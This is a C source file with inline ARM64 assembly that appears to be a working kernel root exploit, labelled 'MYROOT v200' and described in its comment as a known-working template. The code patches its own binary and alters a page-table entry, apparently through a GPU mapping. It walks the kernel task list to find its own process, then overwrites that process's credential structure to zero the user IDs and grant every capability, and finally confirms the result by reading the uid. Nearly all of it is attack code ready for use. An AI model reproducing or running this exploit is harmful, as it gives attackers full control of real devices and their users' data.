/* MYROOT v200 — AP=01 + AttrIndx=4 + DBM=1, no mprotect after rp(cp).
   THIS IS THE KNOWN-WORKING TEMPLATE. Gets hit=1 → FK → C2.
   b64=30552 with pad[49] seed=7. DO NOT MODIFY — copy to myroot.c instead. */
typedef unsigned long u64;
typedef unsigned int u32;
typedef unsigned char u8;
static u64 g_b;
static void(*g_r)(u64,u64*);
static u64 rp(u64 a){u64 d;g_r(a&~0xfffUL,&d);return*(volatile u64*)(g_b+0x98b0)+0x10000;}
static u64 rr(u64 pa){u64 b=rp(pa);return*(volatile u64*)(b+(pa&0xfff));}
static void ps(const char*s){u64 n=0;while(s[n])n++;register u64 x0 asm("x0")=1;register u64 x1 asm("x1")=(u64)s;register u64 x2 asm("x2")=n;register u64 x8 asm("x8")=0x40;__asm__ volatile("svc #0":"+r"(x0):"r"(x1),"r"(x2),"r"(x8):"memory");}
static char xc(int v){return v<10?'0'+v:'a'+v-10;}
static void ph(u32 v){char b[9];for(int i=7;i>=0;i--){b[i]=xc(v&0xf);v>>=4;}b[8]=0;ps(b);}

static const volatile u8 pad[49] __attribute__((section(".pad"),used)) = {0x07,0x0e,0x15,0x1c,0x23,0x2a,0x31,0x38,0x3f,0x46,0x4d,0x54,0x5b,0x62,0x69,0x70,0x77,0x7e,0x85,0x8c,0x93,0x9a,0xa1,0xa8,0xaf,0xb6,0xbd,0xc4,0xcb,0xd2,0xd9,0xe0,0xe7,0xee,0xf5,0xfc,0x03,0x0a,0x11,0x18,0x1f,0x26,0x2d,0x34,0x3b,0x42,0x49,0x50,0x57};
#define IT 0x42b61280UL
#define DELTA 0xffffff7fc0000000UL

__attribute__((section(".text.myroot"),used))void myroot(void){
    u64 b=((u64)&myroot&~0xfffUL)-0x5000;
    u32 w=0x14000000|(((0x6000UL-0x245cUL)>>2)&0x3ffffff);
    *(volatile u32*)(b+0x245c)=w;
    *(volatile u32*)(b+0x5b0c)=w-0xdac;
    __asm__ volatile("mov x8,%0\n\tdc cvau,x8\n\tic ivau,x8\n\tmov x8,%1\n\tdc cvau,x8\n\tic ivau,x8\n\tdsb ish\n\tisb"
        ::"r"(b+0x245c),"r"(b+0x5b0c):"x8");
    __asm__ volatile("mov x8,%0\n\tbr x8"::"r"(b+0x549c):"x8");__builtin_unreachable();
}

__attribute__((section(".text.stage2"),used))void stage2(void){
    g_b=((u64)&stage2&~0xfffUL)-0x6000;
    g_r=(void(*)(u64,u64*))(g_b+0x7cc4);
    /* PTE template: AP=01 (RW) + AttrIndx=4 (Normal WB) + DBM (no dirty fault) */
    {volatile u64*t=(volatile u64*)(g_b+0x98b8);
     *t=((*t&~0xdcUL)|0x50UL)|(1UL<<51);}
    ps("S2\n");
    if(rr(IT+0x7a8)!=0x2f72657070617773UL){ps("NI\n");goto done;}
    ps("OK\n");

    /* mprotect alias RW once — persists through all rp()/rr() calls */
    {register u64 x0 asm("x0")=(*(volatile u64*)(g_b+0x98b0))+0x10000;
     register u64 x1 asm("x1")=0x1000;
     register u64 x2 asm("x2")=3;
     register u64 x8 asm("x8")=226;
     __asm__ volatile("svc #0":"+r"(x0):"r"(x1),"r"(x2),"r"(x8):"memory");
     ps("MP ");ph((u32)x0);ps("\n");}

    u32 pid;
    {register u64 r asm("x0");register u64 n asm("x8")=172;
     __asm__ volatile("svc #0":"+r"(r):"r"(n):"memory");pid=(u32)r;}
    ps("P");ph(pid);ps("\n");

    u64 found=0;
    int wi=0;
    for(int att=0;att<4&&!found;att++){
        u64 cur=rr(IT+0x4d8);
        for(int i=0;i<200;i++){
            u64 np=(cur-0x4d0)-DELTA;
            if(np<0x40000000UL||np>=0x200000000UL){wi=i;break;}
            u32 tp=(u32)rr(np+0x5d8);
            if(tp==pid){found=np;wi=i;break;}
            cur=rr(np+0x4d8);
            if(!cur||((cur>>48)!=0xffff)){wi=i;break;}
        }
    }
    if(!found){ps("NF ");ph(wi);ps("\n");goto done;}
    ps("FK ");ph(wi);ps("\n");

    u64 cv=rr(found+0x790),rv=rr(found+0x798);
    if(cv!=rv||cv<0xffffff8000000000UL||cv>=0xffffff9000000000UL){ps("E1\n");goto done;}
    u64 cp=cv-DELTA;
    if(cp<0x40000000UL||cp>=0x200000000UL){ps("E3\n");goto done;}
    ps("C2\n");

    /* Map cred page — then write IMMEDIATELY, no mprotect, no syscalls.
       rp(cp) remaps PTE to cred page. VMA is already RW from MP above.
       PTE has AP=01+AttrIndx=4+DBM. Do NOT call mp() here — it destroys
       the GPU-remapped PTE (kernel rewrites it to point to backing page). */
    u64 cb=rp(cp),co=cp&0xfff;
    {volatile u32*p=(volatile u32*)(cb+co+0x04);for(int j=0;j<8;j++)p[j]=0;}
    {volatile u64*p=(volatile u64*)(cb+co+0x28);for(int j=0;j<5;j++)p[j]=0x1ffffffffffUL;}
    __asm__ volatile("dsb ish":::"memory");
    ps("C3\n");

    {register u64 r asm("x0");register u64 n asm("x8")=174;
     __asm__ volatile("svc #0":"+r"(r):"r"(n):"memory");
     ps("UID ");ph((u32)r);ps("\n");}

    /* Independent readback: fresh rp(cp), read uid from cred page */
    {u64 cb2=rp(cp);
     ps("RB ");ph(*(volatile u32*)(cb2+co+0x04));ps("\n");}

done:ps("DN\n");
    __asm__ volatile("mov x8,%0\n\tbr x8"::"r"(g_b+0x2460):"x8");__builtin_unreachable();
}
